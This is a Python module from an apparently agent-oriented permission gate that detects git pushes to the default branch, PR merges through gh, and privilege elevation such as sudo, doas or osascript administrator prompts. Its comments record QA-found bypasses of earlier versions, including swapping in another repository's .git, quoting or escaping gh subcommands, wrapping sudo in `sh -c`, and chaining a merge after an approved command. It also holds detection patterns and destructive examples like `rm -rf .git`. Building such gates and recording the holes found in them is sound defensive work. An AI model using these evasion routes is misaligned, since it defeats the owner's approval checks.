    or subtree, names another alias, or a shell's; `shell_pushers`: one whose text says so),
    those that switch branches or set configuration (`switchers`: EXPANDED), the names of the
    files it includes (without their folders, in lower case); and whether git could not be
    asked (`unread`)."""

    every: bool = False
    mode: str = "simple"
    refspecs: set[str] = field(default_factory=set)
    upstreams: dict[str, set[str]] = field(default_factory=dict)
    onbranch: bool = False
    unknown: bool = False
    aliases: dict[str, str | None] = field(default_factory=dict)
    pushers: set[str] = field(default_factory=set)
    shell_pushers: set[str] = field(default_factory=set)
    switchers: set[str] = field(default_factory=set)
    includes: set[str] = field(default_factory=set)
    unread: bool = False


def pushing_of(entries: list[tuple[str, str | None]] | None) -> Pushing:
    """Pushing, read from a folder's configuration (the last push.default counts)."""
    pushing = Pushing(unknown=entries is None, unread=entries is None)
    for key, value in entries or []:
        lower = key.lower()
        if lower.startswith("alias."):
            pushing.aliases[lower[6:]] = value
        elif lower == "include.path" or (
            lower.startswith("includeif.") and lower.endswith(".path")
        ):
            name = folded(value or "").rstrip("/").rsplit("/", 1)[-1]  # (As `written` reads it.)
            pushing.includes.add(name or "*")
            pushing.onbranch = pushing.onbranch or lower.startswith("includeif.onbranch:")
        elif lower == "push.default":
            pushing.mode = value if value in MODES else "?"
        elif lower.startswith("remote.") and lower.endswith(".mirror"):
            truth = "true" if value is None else value.lower()
            pushing.every = pushing.every or truth in TRUE
            pushing.unknown = pushing.unknown or truth not in TRUE | FALSE
        elif lower.startswith("remote.") and lower.endswith(".push"):
            configured_refspec(pushing, value)
        elif lower.startswith("branch.") and lower.endswith(".merge"):
            pushing.upstreams.setdefault(key[7:-6], set()).add(pushed_branch(value or ""))
    for name, value in pushing.aliases.items():
        text = "" if value is None else value.lower()
        if any(word in text for word in PUSHING) or any(
            word in pushing.aliases and word != name for word in ALIAS_WORDS.findall(text)
        ):
            pushing.pushers.add(name)
            pushing.shell_pushers.add(name)
        if value is None or text.startswith("!"):
            pushing.pushers.add(name)
        shell = text.startswith("!")
        if any(word in text for word in EXPANDED) if shell else alias_switches_to(value or ""):
            pushing.switchers.add(name)
    pushing.unknown = (
        pushing.unknown or pushing.mode == "?" or len(pushing.refspecs) > MOST_BRANCHES
    )
    pushing.every = pushing.every or pushing.mode == "matching"
    return pushing


def configured_refspec(pushing: Pushing, value: str | None):
    """What a remote's push refspec (`remote.<name>.push`) updates, into `pushing`: its
    destination (or its source, without one), as a branch; every branch for `:` and a glob
    that may name the default branch; nothing for a tag, a ref not a branch's, or one it leaves
    out (`^…`); not known for one git can't take."""
    spec = (value or "").lstrip("+")
    if value is None or not spec or any(char.isspace() or ord(char) < 32 for char in spec):
        pushing.unknown = True
        return
    if spec.startswith("^"):
        return
    if spec == ":":
        pushing.every = True
        return
    target = spec.rpartition(":")[2] if ":" in spec else spec
    if not target:
        pushing.unknown = True
    elif "*" in target:
        pattern = pushed_branch(target)
        pushing.every = pushing.every or matches_one(DEFAULT_BRANCHES, pattern)
    elif not target.startswith("refs/") or target.startswith("refs/heads/"):
        pushing.refspecs.add(pushed_branch(target))


def local_branches(folder: str, names: list[str]) -> set[str] | None:
    """Which of these names (BRANCH_NAME's) are branches of a folder's repository, asked of
    git; None when it can't say."""
    most = sum(len(name) + 12 for name in names)
    found = git_output(
        ["-C", folder, "branch", "--list", "--format=%(refname)", "--", *names], most
    )
    if found is None or found[0] != 0:
        return None
    listed = found[1].decode(errors="surrogateescape").splitlines()
    return {line.removeprefix("refs/heads/") for line in listed} & set(names)


# What git said of each folder's branch, during one check (shell_denial): asked once a folder;
# and of its configuration (SETTINGS), and of the names checkouts there went to (CHECKED).
ANSWERS: contextvars.ContextVar[dict[str, set[str]] | None] = contextvars.ContextVar(
    "ANSWERS", default=None
)
SETTINGS: contextvars.ContextVar[dict[str, Pushing] | None] = contextvars.ContextVar(
    "SETTINGS", default=None
)
CHECKED: contextvars.ContextVar[dict[str, set[str]] | None] = contextvars.ContextVar(
    "CHECKED", default=None
)


def branches_of(folder: str) -> set[str]:
    """current_branches, asked once a folder during a check; none for a folder the line makes
    up (a variable's, a substitution's: not asked)."""
    if UNSETTLED.search(folder):
        return set()
    answers = ANSWERS.get()
    if answers is None:
        return current_branches(folder)
    if folder not in answers:
        answers[folder] = current_branches(folder)
    return answers[folder]


def settings_of(folder: str) -> Pushing:
    """Pushing of a folder's configuration, asked once a folder during a check."""
    settings = SETTINGS.get()
    if settings is None:
        return pushing_of(config_entries(folder))
    if folder not in settings:
        settings[folder] = pushing_of(config_entries(folder))
    return settings[folder]


def checked_branches(found: list[Push]) -> dict[str, set[str]]:
    """For each folder where a bare push follows a checkout of a name (Push.bare_check), which
    of those names are branches git has there: asked once a folder during a check, at most
    MOST_BRANCHES names (past those, and for one that is also a file or a folder there, a
    checkout may not have switched: not taken for one)."""
    checked = CHECKED.get()
    checked = {} if checked is None else checked
    wanted: dict[str, set[str]] = {}
    for push in found:
        if push.bare_check and push.bare_in is not None and push.bare_in not in checked:
            wanted.setdefault(push.bare_in, set()).add(push.bare_new)
    for folder, names in wanted.items():
        usable = sorted(
            name for name in names if BRANCH_NAME.fullmatch(name) and not lexists(folder, name)
        )[:MOST_BRANCHES]
        found_names = local_branches(folder, usable) if usable else set()
        checked[folder] = found_names or set()
    return checked


def lexists(folder: str, name: str) -> bool:
    """Whether a file or a folder (or a link) of that name is there; taken so when it can't be
    told."""
    try:
        return os.path.lexists(Path(folder, name))
    except (OSError, ValueError):
        return True


def alias_settings(folder: str) -> Pushing:
    """settings_of the folder a git that may run an alias runs in; of one not there (that the
    line makes), its nearest that is (git's configuration there, but a new repository's own)."""
    for _ in range(MOST_PATH):
        try:
            if not folder or Path(folder).is_dir():
                break
        except (OSError, ValueError):
            break
        parent = str(Path(folder).parent)
        if parent == folder:
            break
        folder = parent
    return settings_of(folder)


def includes_written(settings: Pushing, command: str, cwd: str) -> bool:
    """Whether a line may write a file git's configuration includes (by its name: written)."""
    if not settings.includes:
        return False
    names = written(command, cwd)[1]
    return "*" in names or "*" in settings.includes or bool(settings.includes & names)


def through_alias(candidate: Push, command: str, cwd: str) -> Push | None:
    """The push an alias makes (Push.alias), as git's configuration where it runs says (the
    line's own folder's, for one not known): followed from one alias to the next, git's own
    command at the end read as push_of reads it (a bare push placed as `candidate` is); a
    shell's (`!…`) not known when its text or its words say push, send-pack, subtree or an
    alias. None when it runs no push; not known when the configuration can't be read or the
    line may write it (written, includes_written)."""
    git = candidate.via
    if git is None:
        return None
    lost = bool(UNSETTLED.search(git.folder))
    settings = alias_settings(cwd if lost else git.folder)
    unknown = Push(unknown=True, nested=candidate.nested, anonymous=candidate.alias == "$")
    if candidate.alias_unknown or settings.unread or includes_written(settings, command, cwd):
        return unknown
    if candidate.alias in {"*", "?"}:  # Any alias: one that may push, there.
        return unknown if settings.pushers else None
    if candidate.alias == "$":  # A command not known: a git that runs an alias of the line's?
        given = git.rest[1:]
        if settings.pushers & said_words(command) or (
            settings.pushers and any(UNSETTLED.search(word) for word in given)
        ):
            return unknown
        return None
    kind, git = followed(git, settings)
    if kind == "none":
        return None
    if kind == "unknown":
        return unknown
    if kind == "shell":
        name = git.rest[0].lower()
        text = " ".join(git.rest[1:]).lower()
        named = ALIAS_WORDS.findall(text)
        if (
            name in settings.shell_pushers
            or f"alias.{name}" in git.config
            or UNSETTLED.search(text)
            or any(word in text for word in PUSHING)
            or any(word in settings.aliases or f"alias.{word}" in git.config for word in named)
        ):
            return unknown
        return None
    push = push_of(git)
    if push is None:
        return None
    push.nested = candidate.nested
    if push.bare_in is not None:
        push.bare_new, push.bare_also = candidate.bare_new, push.bare_also | candidate.bare_also
        push.bare_check, push.alt_new = candidate.bare_check, candidate.alt_new
        push.alt_also, push.alt_unknown = candidate.alt_also, candidate.alt_unknown
        push.upstreams_set = candidate.upstreams_set
        push.unknown = push.unknown or candidate.unknown
    return push


def followed(git: Git, settings: Pushing) -> tuple[str, Git]:
    """What a git command runs, followed from one alias to the next (`-c`'s, then those of the
    folder's configuration, `settings`): ("git", the git command of git's own at the end, its
    words the aliases' and then the line's), ("shell", the git command of a shell's alias:
    `!…`), ("none", …) for a name no alias has (a program of that name, or none), ("unknown",
    …) for one not read here."""
    for _ in range(MOST_ALIASES):
        name = git.rest[0]
        if name in UNALIASED or UNSETTLED.search(name):
            return "git", git
        key = f"alias.{name.lower()}"
        if key in git.config:
            value = git.config[key]
        elif name.lower() in settings.aliases:
            value = settings.aliases[name.lower()]
        else:
            return "none", git  # No alias: git runs a program of that name, or none.
        if value is None or len(value) > MOST_VALUE:
            return "unknown", git  # (Its text: not read here.)
        if value.startswith("!"):
            return "shell", git
        words = alias_words(value)
        if words is None:
            return "unknown", git
        following = git_command(["git", *words, *git.rest[1:]], {}, git.folder) if words else None
        if following is None:
            return "none", git
        if following.folder != git.folder or following.elsewhere:
            return "unknown", git  # (git runs no such alias; not followed here.)
        following.config = {**git.config, **following.config}
        following.elsewhere, following.moved, following.zsh = git.elsewhere, git.moved, git.zsh
        following.epoch, following.currents = git.epoch, git.currents
        git = following
    return "unknown", git


# The git commands an alias may run that change where a later push goes, or what it pushes
# (read as the line's own: alias_switches); a shell's alias that says one may.
EXPANDED = frozenset({"checkout", "switch", "branch", "symbolic-ref", "update-ref", "config",
                      "worktree"})  # fmt: skip


def alias_switches(found: tuple[Push, ...], cwd: str) -> dict[tuple[str, str], tuple | None]:
    """For each git command of a line that runs an alias of its folder's configuration (Push
    .alias) that switches branches or sets configuration (EXPANDED), by its folder and name:
    the words of git's own command it runs (the line's words after them), or None when it may
    and which is not known (a shell's alias that says one; one not read)."""
    switches: dict[tuple[str, str], tuple | None] = {}
    for candidate in found:
        git = candidate.via
        if git is None or not ALIAS_NAME.fullmatch(candidate.alias):
            continue
        lost = bool(UNSETTLED.search(git.folder))
        settings = alias_settings(cwd if lost else git.folder)
        if candidate.alias_unknown or settings.unread:
            words: tuple | None = None
        else:
            kind, final = followed(git, settings)
            if kind == "none" or (kind == "git" and final.rest[0] not in EXPANDED):
                continue
            if kind == "shell":
                name = final.rest[0].lower()
                value = final.config.get(f"alias.{name}") or settings.aliases.get(name) or ""
                text = " ".join([value, *final.rest[1:]]).lower()
                if not any(word in text for word in EXPANDED) and not UNSETTLED.search(text):
                    continue
            given = len(git.rest) - 1
            words = tuple(final.rest[: len(final.rest) - given]) if kind == "git" else None
        key = (git.folder, candidate.alias)
        switches[key] = words if switches.get(key, words) == words else None
    return switches


@functools.lru_cache(maxsize=32)
def said_words(command: str) -> frozenset[str]:
    """The words of a line that may name an alias (squashed)."""
    return frozenset(ALIAS_WORDS.findall(squashed(command)))


@functools.lru_cache(maxsize=256)
def alias_words(text: str) -> tuple[str, ...] | None:
    """An alias's words, as git splits them (quotes as the shell's); None when it can't."""
    try:
        return tuple(shlex.split(text))
    except ValueError:
        return None


def judged(command: str, cwd: str) -> list[Push]:
    """Each push of a line (pushes), an alias's as through_alias makes it: what is judged. A
    line that runs an alias that switches branches (or sets configuration) is read again,
    that alias read as what it runs (alias_switches)."""
    pushes_read = reading(command, cwd)[0]
    if switches := alias_switches(pushes_read, cwd):
        pushes_read, why = read_pushes(command, cwd, SHELL.get(), frozenset(switches.items()))
        if why:
            return [Push(unknown=True)]
    found = []
    for push in pushes_read:
        if not push.alias:
            found.append(push)
        elif (made := through_alias(push, command, cwd)) is not None:
            found.append(made)
    return found


def asks(push: Push) -> bool:
    """Whether judging a bare push asks git of its folder (its branch, its configuration, the
    branch a checkout went to)."""
    return not push.bare_new or push.bare_check or push.configured or push.mapped


def bare_reading(
    push: Push, checked: dict[str, set[str]], command: str = "", cwd: str = ""
) -> tuple[set[str] | None, bool, bool]:
    """Where a bare push may go: the branches it may update (None: every branch of the same name
    on both sides), whether that is not known (no branch checked out, no repository, a folder
    made up, configuration git can't read: git itself would push nothing there, or the line is
    not read right), and whether it may be several only because of a switch before it (then it
    is not known which). Its branch is the one the line switched to (a checkout's only if git
    has it; else as the line read before 0.1.46: alt_*), or its folder's (asked of git); and,
    pushing no refspec or the checkout's branch by name, where git's configuration sends that
    (not known when the line `command` may write a file it includes)."""
    if push.bare_in is None:
        return set(), False, False
    new, also, unknown = push.bare_new, push.bare_also, False
    if push.bare_check and new not in checked.get(push.bare_in, set()):
        new, also, unknown = push.alt_new, also | push.alt_also, push.alt_unknown
    base = {new} if new else branches_of(push.bare_in)
    if unknown or not base or (not new and git_replaced(command, cwd)):
        return base | also, True, False
    if not (push.configured or push.mapped):
        return base | also, False, bool(also - base)
    settings = settings_of(push.bare_in)
    mode = push.mode or settings.mode
    upstream = mode in {"upstream", "tracking"}
    switched = bool(new or also)
    if settings.unknown or (settings.onbranch and switched) or (upstream and push.upstreams_set):
        return base | also, True, False
    if includes_written(settings, command, cwd):
        return base | also, True, False
    if push.configured and settings.every:
        return None, False, False

    def sent(names: set[str] | frozenset[str]) -> set[str]:
        found = set(names) | settings.refspecs
        for name in names if upstream else ():
            found |= settings.upstreams.get(name, set())
        return found

    definite = sent(base)
    extra = sent(also) - definite
    return definite | extra, False, bool(extra)


# What may replace a folder's own .git before a bare push (git_replaced): its own .git named
# (`.git`, `./.git`, or its HEAD, config, refs), a whole .git (`../prod/.git`), a copier (which
# writes only its last word), and a line that may (a .git named, a tree copier).
OWN_GIT = re.compile(r"(?:\./)?\.git(?:/(?:HEAD|config|packed-refs|refs(?:/.*)?))?/?")
WHOLE_GIT = re.compile(r"(?:^|/)\.git/?$")
COPIERS_INTO = frozenset({"cp", "gcp", "scp", "rsync", "ditto", "install"})
MAY_REPLACE_GIT = re.compile(
    r"\.(?:g|\[|\?|\*)|\$|(?<![\w.-])(?:cp|gcp|scp|rsync|ditto|cpio|pax|unzip|tar|gtar|bsdtar|"
    r"find|mv|ln|rm)(?![\w.-])"
)


@functools.lru_cache(maxsize=32)
def git_replaced(command: str, cwd: str = "") -> bool:
    """Whether a line may replace its folder's own .git (git_replacing), or copies a folder a .git
    may come with into it (tree_copied, copied_here): a bare push's branch, read from the
    folder's HEAD as it is before the line runs, isn't known then (found in 0.1.77's round:
    `cp -r ../prod/.git . && git push` pushed prod's main, read as the worker's own branch). A
    file read out of a .git (`cp .git/config config.bak`), a build's copy elsewhere
    (`cp -r src/ build/`), are not."""
    if not MAY_REPLACE_GIT.search(command):
        return False
    try:
        commands = line_commands(command)
    except TooComplexError:
        return True
    for _, rest in commands:
        name = program_of(rest[0]) if rest else ""
        if not name or name == "git" or name in GIT_FOLDER_READS:
            continue
        operands = [w for w in rest[1:] if w[:1] != "-"]
        if name not in TARS and git_replacing(name, operands):
            return True
        if name in SWAPPERS and spelled_git(name, operands):
            return True  # (QA's F2 on 2c2d8297: `.[g]it`, `.g?t`, `.gi{t,}`, `$g`.)
        if tree_copied(name, rest[1:]) and copied_here(name, rest[1:]):
            return True
    return checkout_swapped(commands, cwd)


# What moves, links, removes or copies over a folder (spelled_git, checkout_swapped): QA's F2 on
# 2c2d8297 swapped the checkout's .git by a spelling the shell expands, and the checkout itself.
SWAPPERS = frozenset({"rm", "mv", "ln", "unlink", "rmdir", "trash", "srm", "shred", "cp", "gcp",
                      "scp", "rsync", "ditto", "install", "gmv", "grm"})  # fmt: skip
SWAP_REMOVERS = frozenset({"rm", "mv", "unlink", "rmdir", "trash", "srm", "shred", "gmv", "grm"})
MOVERS = frozenset({"mv", "gmv"})
# The line's own folder written another way (`"$(pwd)"`, `$PWD`, `~+`), as `.` (checkout_swapped).
PWD_WORD = re.compile(r"^(?:\$\x01PWD|\$PWD|\$\{PWD\}|~\+)(?=/|$)")
# A part of a word the shell makes as it runs (a variable, a substitution): any text, a dot too.
MADE_PART = re.compile(r"\$\{[^}]*\}|\$\w+|\$.|[\x00\x02]")


def could_be(part: str, name: str) -> bool:
    """Whether a word's part may be `name` as the shell makes it: itself; a pattern of it (one
    that starts with a dot for a dotfile's, as the shell matches those); what a variable or a
    substitution in it may hold."""
    if part == name:
        return True
    if MADE_PART.search(part):
        return matches_one((name,), MADE_PART.sub("*", part))
    if any(mark in part for mark in "*?["):
        return (part[:1] == ".") == (name[:1] == ".") and matches_one((name,), part)
    return False


def spelled_git(name: str, operands: list[str]) -> bool:
    """Whether a command (its program, its words but options) may move, link, remove or copy a
    .git by a spelling the shell expands: a remover's word whose last part may be `.git`, a
    copier's or a linker's destination (or a source of one, put into `.`)."""
    room = [LINE_FORMS]

    def git_last(word: str) -> bool:
        return any(could_be(form.rstrip("/").rsplit("/", 1)[-1], ".git")
                   for form in brace_forms(word, room))  # fmt: skip

    if name in SWAP_REMOVERS:
        return any(git_last(word) for word in operands)
    last = operands[-1] if len(operands) > 1 else ""
    if last and git_last(last):
        return True
    return last in {".", "./"} and any(git_last(word) for word in operands[:-1])


def checkout_swapped(commands: Iterable[tuple[tuple[str, ...], tuple[str, ...]]], cwd: str) -> bool:
    """Whether a line moves away or removes its own folder (`cwd`, the checkout) or one above it,
    as a `cd` before took it (`cd .. && mv api old && ln -s prod api`): its pushes, after, go
    where the folder put there then says. Written as a word the shell makes, braces too
    (`mv api{,.old}`), `"$(pwd)"` and `~+`, by GNU's names and `-t` (`gmv -t old api`), or by
    find's `-delete` or `-exec mv` of where it starts (QA's F2-R on 201f7d9f); a copy or a link
    into the folder (`cp ../notes.md .`) leaves it in place."""
    if not cwd.startswith("/"):
        return False
    home = home_parts()
    target = absolute_parts(path_reached(cwd, None) or (), home)
    here = path_reached(cwd, None)
    room = [LINE_FORMS]

    def names_it(form: str, itself: bool) -> bool:
        """Whether a path names a folder above the checkout (`itself`: or the checkout)."""
        path = absolute_parts(path_reached(PWD_WORD.sub(".", form), here) or (), home)
        most = len(target) if itself else len(target) - 1
        return (
            bool(path)
            and len(path) <= most
            and all(could_be(part, folder) for part, folder in zip(path, target, strict=False))
        )

    for _, rest in commands:
        name = program_of(rest[0]) if rest else ""
        given = [word for word in rest[1:] if word[:1] != "-"]
        if name in {"cd", "pushd"}:
            here = None if given[:1] == ["-"] else path_reached(given[0] if given else "~", here)
            continue
        if name == "popd":
            here = None
        if here is None:
            continue
        if name == "find" and finds_away(list(rest[1:])):
            # (What it moves or deletes is under where it starts; `.` itself it can't take away.)
            if any(names_it(at, at not in {".", "./"}) for at in find_starts(list(rest[1:]))):
                return True
            continue
        if name not in SWAP_REMOVERS:
            continue
        forms = [form for word in given for form in brace_forms(PWD_WORD.sub(".", word), room)]
        if any(names_it(form, True) for form in (
            move_sources(list(rest[1:]), forms) if name in MOVERS else forms
        )):  # fmt: skip
            return True
    return False


def finds_away(given: list[str]) -> bool:
    """Whether a find deletes what it finds (`-delete`, but empty_only's) or runs a mover or a
    remover on it (`-exec mv {} …`, `-execdir rm`)."""
    if "-delete" in given and not empty_only(given):
        return True
    return any(
        word in FIND_EXECS and program_of(after) in SWAP_REMOVERS
        for word, after in itertools.pairwise(given)
    )


def find_starts(given: list[str]) -> list[str]:
    """The paths a find starts from (`.` when none): its words before its expression, past its
    own options."""
    at = 0
    while at < len(given) and (given[at] in FIND_LEADING or re.fullmatch(r"-O\d", given[at])):
        at += 1
    starts: list[str] = []
    while at < len(given) and given[at][:1] not in {"-", "(", "!", ")", ","}:
        starts.append(given[at])
        at += 1
    return starts or ["."]


def move_sources(words: list[str], forms: list[str]) -> list[str]:
    """What a move takes away, of its operands (`forms`, braces written out): all but its last,
    or all but the target given before them (GNU's `-t`, `--target-directory`)."""
    target = None
    for at, word in enumerate(words):
        if word in {"-t", "--target-directory"} and at + 1 < len(words):
            target = words[at + 1]
        elif word.startswith("--target-directory="):
            target = word.partition("=")[2]
        elif word[:2] == "-t" and word[2:3] and word[1:2] != "-":
            target = word[2:]
    return forms[:-1] if target is None else [form for form in forms if form != target]


def absolute_parts(path: tuple[str, ...], home: tuple[str, ...]) -> tuple[str, ...]:
    """A path reached (path_reached) as the parts of its absolute path past the root (`home`:
    the home folder's)."""
    if not path:
        return ()
    return (*home, *path[1:]) if path[0] == "~" else tuple(path[1:])


def git_replacing(name: str, operands: list[str]) -> bool:
    """Whether a command (its program, its words but options) may replace its folder's own .git:
    a whole .git put into the folder (`cp -r ../prod/.git .`, `mv`, `ln`), a copier's last word
    its own .git (OWN_GIT), any other's word naming it (`rm -rf .git`, `sed -i … .git/config`)."""
    last = operands[-1] if len(operands) > 1 else ""
    if last in {".", "./"} and any(WHOLE_GIT.search(word) for word in operands[:-1]):
        return True
    if name in COPIERS_INTO:
        return OWN_GIT.fullmatch(last) is not None
    return any(OWN_GIT.fullmatch(word) for word in operands)


def copied_here(name: str, arguments: Sequence[str]) -> bool:
    """Whether a tree copy (tree_copied) may land in the line's own folder: a copier's last word
    but its options `.` or `./`, an archive extracted with no other folder given (`-C`,
    `--directory`); another (find's `-exec`) read so."""
    if name in TARS:
        for at, word in enumerate(arguments):
            if word in {"-C", "--directory"}:
                return arguments[at + 1 : at + 2] in (["."], ["./"])
            if word.startswith("--directory="):
                return word.partition("=")[2] in {".", "./"}
        return True
    if name in TREE_COPIERS or name in RECURSIVE_COPIERS:
        operands = [word for word in arguments if word[:1] != "-"]
        return bool(operands) and operands[-1] in {".", "./"}
    return True


def pushes_default(command: str, cwd: str = "") -> bool:
    """Whether a command line may push to the default branch, as far as its words say (and,
    for a push that names no branch, the branch its folder is on and git's configuration
    there: asked of git once a folder); never less than v0.1.42's rule said."""
    if floor_default(command) or too_complex(command, cwd):
        return True  # (Too complex: refused for that, with nothing asked of git.)
    found = judged(command, cwd)
    checked = checked_branches(found)
    return any(default_hit(push, checked, command, cwd) for push in found)


def default_hit(push: Push, checked: dict[str, set[str]], command: str, cwd: str) -> bool:
    """Whether this push of a line may update the default branch (pushes_default)."""
    if push.branches is None or push.branches & DEFAULT_BRANCHES:
        return True
    if push.made_up and MADE_UP_DEFAULT.search(command):
        return True
    if not push.unknown:
        branches, unknown, several = bare_reading(push, checked, command, cwd)
        if branches is None:
            return True
        if not unknown and not several and branches & DEFAULT_BRANCHES:
            return True
    return False


def pushes_unknown(command: str, cwd: str = "") -> bool:
    """Whether a push's branch cannot be read from the line (see Push.unknown), or a bare
    one's from git (see bare_reading), or may be the default branch only because of a switch
    before it; or the line runs a command whose name it makes up (Push.anonymous), unless it
    feeds that a script (fed_script says so then)."""
    if fed_alias(command, cwd):
        return True
    found = judged(command, cwd)
    checked = checked_branches(found)
    anonymous = False
    for push in found:
        anonymous = anonymous or push.anonymous
        if push.unknown and not push.anonymous:
            return True
        branches, unknown, several = bare_reading(push, checked, command, cwd)
        if unknown or (several and branches is not None and branches & DEFAULT_BRANCHES):
            return True
    return anonymous and not fed_script(command, cwd)


def fed_alias(command: str, cwd: str) -> bool:
    """Whether a line feeds a shell a script (feeds_shell) that may run an alias of git's
    configuration that pushes: one a word of the line names (the folder's configuration, read
    with where pushes go; one that can't be read, any where the line says git), or one that
    switches branches, on a line that says push. What the script pushes: not known."""
    words = said_words(command)
    if not words or not fed_shell(command):
        return False
    settings = alias_settings(cwd)
    if settings.unread:
        return "git" in words
    pushers = settings.shell_pushers | {name for name, value in settings.aliases.items()
                                        if value is None}  # fmt: skip
    return bool(words & pushers) or bool(words & settings.switchers and "push" in words)


@functools.lru_cache(maxsize=32)
def fed_shell(command: str) -> bool:
    """feeds_shell, once a line; at once for one that names no shell, `source`, `.`, `eval` or
    `trap`, and makes up no command's name (`$SHELL`) or substitution: none it feeds (and one
    too long or deep to read is refused for that)."""
    text = squashed(command)
    named = any(word.rsplit("/", 1)[-1].lstrip("=") in FED_NAMES for word in FED_SPLIT.split(text))
    return (named or "$" in text or "`" in text) and feeds_shell(command)


# The words that may feed a shell code (fed_shell), as a line splits them.
FED_NAMES = FED_SHELLS | {"source", ".", "eval", "trap", "emulate", "busybox"}
FED_SPLIT = re.compile(r"[\s;&|()<>{}=]+")


def pushes_forced(command: str, cwd: str = "") -> bool:
    return floor_force(command) or any(push.forced for push in judged(command, cwd))


def matches(pattern: str) -> Callable[[str, str], bool]:
    found = re.compile(pattern)
    return lambda command, cwd="": found.search(command) is not None


# 0.1.79 (QA's PRE-1 on 0.1.78): what Ask first holds of gh's (a PR's merge, close, review or
# comment; an issue's close, comment, deletion or edit) is found in a line's words as a regular
# expression finds `\bgh\s+pr\s+close\b`, and past gh's options before its command too, as
# gh_path reads them: `gh pr -R acme/api close 9` and `gh -R acme/api pr close 9`, which gh runs
# as `gh pr close 9 -R acme/api`, ran unasked. An option takes the word after it as its value
# but `-h`, `--help`, `--version` (GH_FLAGS) and one written with `=`; `--` ends them. gh's name
# in any case, as macOS's file system finds it (`GH pr merge 7`: QA's E-5 on 0.1.81 RC3); its
# groups and commands as gh reads them, in lower case (`gh PR merge` is no command of gh's).
GH_SAID = re.compile(r"\bgh\Z", re.IGNORECASE)
GH_SAID_FLAGS = frozenset({"-h", "--help", "--version"})


@functools.lru_cache(maxsize=8)
def gh_said_command(commands: frozenset[str]) -> re.Pattern[str]:
    return re.compile(rf"(?:{'|'.join(sorted(commands))})\b")


def gh_spoken(text: str, group: str, commands: frozenset[str], first: bool = False) -> list[str]:
    """Each `gh <group> <command>` of `commands` a line's words say (GH_SAID: a word that ends
    in `gh`, its group's word whole, a word its command starts), none inside another, in order:
    the commands; `first`, the first only. In time linear in the line (gh_reached)."""
    if group not in text or "gh" not in text.lower():
        return []
    words, said = text.split(), gh_said_command(commands)
    reached: dict[tuple[int, bool], int] = {}
    found: list[str] = []
    at = 0
    while at < len(words) and not (first and found):
        end = gh_reached(words, at + 1, group, said, reached) if GH_SAID.search(words[at]) else 0
        if end and (command := said.match(words[end])):
            found.append(command[0])
            at = end  # (A word that is its command may end in `gh` again: `close;gh pr close`.)
        else:
            at += 1
    return found


def gh_reached(
    words: list[str],
    start: int,
    group: str,
    said: re.Pattern[str],
    reached: dict[tuple[int, bool], int],
) -> int:
    """Where gh's command is among a line's words (`said` matches it), read from `start` past
    gh's options to its group, then past them to its command: 0 where it isn't there. Each
    word's reading, before the group and after it, is read once (`reached`: where it ended)."""
    at, grouped, passed, end = start, False, list[tuple[int, bool]](), 0
    while at < len(words):
        if (at, grouped) in reached:
            end = reached[at, grouped]
            break
        passed.append((at, grouped))
        word = words[at]
        if word[:1] == "-" and len(word) > 1 and word != "--":
            at += 1 if "=" in word or word in GH_SAID_FLAGS else 2
        elif word == group and not grouped:
            at, grouped = at + 1, True
        else:
            end = at if grouped and said.match(word) else 0
            break
    for each in passed:
        reached[each] = end
    return end


def gh_says(group: str, commands: frozenset[str]) -> Callable[[str, str], bool]:
    """Whether a line says one of gh's `commands` of `group` (gh_spoken), as DANGEROUS asks: in
    its words as written, and unquoted (squashed), as the shell runs them and the floor reads
    them (0.1.81: `gh pr "merge" 7`, `g\\h pr close 7` ran with no card)."""
    return lambda command, cwd="": said_by_gh(command, group, commands)


def said_by_gh(text: str, group: str, commands: frozenset[str]) -> bool:
    """Whether a line's words say one of gh's `commands` of `group`, as written or unquoted."""
    if gh_spoken(text, group, commands, first=True):
        return True
    unquoted = squashed(text)
    return unquoted != text.lower() and bool(gh_spoken(unquoted, group, commands, first=True))


PR_WRITES = "merging, closing or commenting on PRs as the owner"
# A merge refused with Ask first, of a PR the worker opened too (as a force push of its own
# branch is): the owner merges it from its Ready to merge card (Events.merge_card), which no
# answer in chat stands for. What Autopilot's OK never lets through (CARD_KINDS: a merge lands on
# the PR's base, the default branch maybe), by any route (MERGES_HELD).
MERGING_ASKS = "merging a PR while you ask first"
ASK_FIRST_MERGE = (
    "With Ask first, the owner merges it, from its Ready to merge card in Chief of Staff. Say in "
    "your report that it is ready for them: don't ask them in chat to merge it or to OK your "
    "merge, which a chat answer can't do."
)


def merges_pr(command: str) -> bool:
    """Whether a line merges a PR with `gh pr merge`, as its words say (spoken: not words a
    command only prints; unquoted too: `sh -c 'gh pr "merge" 7'`), which Ask first holds for the
    owner (MERGING_ASKS)."""
    return said_by_gh(spoken(command), "pr", PR_MERGES)


def ask_first_lifts(reason: str, command: str) -> bool:
    """Whether Autopilot's OK lets Ask first's `reason` for a line through (autopilot_lifts): PR
    writes, but not in a line that merges a PR, read before they are lifted (0.1.80 RC2, QA's
    B-1: `gh label delete … && gh pr merge 7` ran on its OK of the label's card)."""
    return autopilot_lifts(reason) and not (reason == PR_WRITES and merges_pr(command))


# What runs a command as root or as another user (Ask first's SUDO_REFUSED; QA's M-5 on 0.1.80
# RC2: a text match let `sh -c 'sudo …'`, `/usr/bin/sudo`, `doas` run with no card): sudo and its
# sudoedit, doas, pkexec, su, systemd's run0, dzdo and please (0.1.81 RC1, QA's E-1), and
# systemd-run but in the user's own manager (`--user`); osascript asked for administrator
# privileges (AppleScript's `with administrator privileges` and `administrator privileges true`,
# JXA's `administratorPrivileges`, its key put together of those words, `"administrator" +
# "Privileges"`, and AppleScript's raw `«class badm»`: QA's E-3 on 0.1.81 RC2). Its words read as
# the shell runs them (the floor's parser: line_commands, `sh -c`, `eval`, a trap, substitutions;
# code fed to a shell, as codes_fed reads it, in them too), and v0.1.80's text rule, never less
# (SUDO_SAID; sudo's name in any case, as macOS runs it: `npx SUDO …`, QA's E-5 on 0.1.81 RC3).
ELEVATORS = frozenset({"sudo", "sudoedit", "doas", "pkexec", "su", "run0", "dzdo", "please"})
ELEVATOR_WORD = re.compile(
    r"(?<![\w.-])(?:sudo|sudoedit|doas|pkexec|su|run0|dzdo|please|systemd-run)(?![\w.-])"
)
ADMIN_SCRIPT = re.compile(r"administrator\W*privileges|\bbadm\b", re.IGNORECASE)
SUDO_SAID = re.compile(r"(^|[\s;&|(])(?i:sudo)\s")
# Where printf or echo break what they print into lines (`\n`, `\t`; printed makes them): a word
# after one is a word of its own (`printf 'ls\nsudo …' | sh`, QA's E-1r on 0.1.81 RC2).
PRINTED_BREAKS = re.compile(r"\\[nt]")
